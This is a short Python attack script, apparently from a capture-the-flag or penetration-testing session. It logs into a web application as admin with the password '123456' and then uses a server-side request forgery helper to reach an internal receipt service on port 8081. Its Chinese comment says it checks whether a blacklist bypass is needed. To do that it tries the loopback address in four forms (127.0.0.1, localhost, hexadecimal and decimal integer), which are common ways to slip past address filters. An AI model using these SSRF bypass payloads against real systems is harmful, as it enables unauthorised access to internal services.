from h import login, ssrf
s=login("admin","123456")
# 验证黑名单绕过必需性
for u in ["http://127.0.0.1:8081/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3",
          "http://localhost:8081/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3",
          "http://0x7f000001:8081/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3",
          "http://2130706433:8081/receipt/a3642df2-a544-4410-ba03-3aa60b48caf3"]:
    r=ssrf(s,u)
    print(u.split("/receipt")[0], "=>", (r.get("body") or r.get("error"))[:60])
